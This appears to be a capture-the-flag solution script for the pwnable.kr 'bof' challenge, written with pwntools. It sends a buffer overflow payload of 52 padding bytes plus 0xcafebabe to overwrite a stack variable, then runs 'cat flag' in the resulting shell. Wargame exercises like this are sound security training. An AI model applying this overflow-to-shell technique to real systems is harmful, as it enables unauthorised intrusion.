import argparse
import sys, os
sys.path.append(os.environ.get('PWNFAST_PATH'))
from pwn import *
from pwnfast import *

_p = argparse.ArgumentParser()
_p.add_argument('-d', action="store_true")
_p.add_argument('-r', action="store_true")
_p.add_argument('-s', action="store_true")
args = _p.parse_args()

#context.terminal = ['tmux', 'splitw', '-v', '-p', '90']

PROG = './bof'
host, port = 'pwnable.kr', 2222

def start():
    if args.r:
        return PwnRemote(PROG, host, port)
    elif args.s:
        return PwnSsh(['nc', '0', '9000'], 'bof', host, port, 'guest')
    else:
        return PwnLocal(PROG, args.d)


### ------------------ EXPLOIT ------------------ ###

r = start()

pay = b'A' * 52
pay += p32(0xcafebabe)

r.sl(pay)
r.sl(b'cat flag')
print(r.rl())

r.io.close()
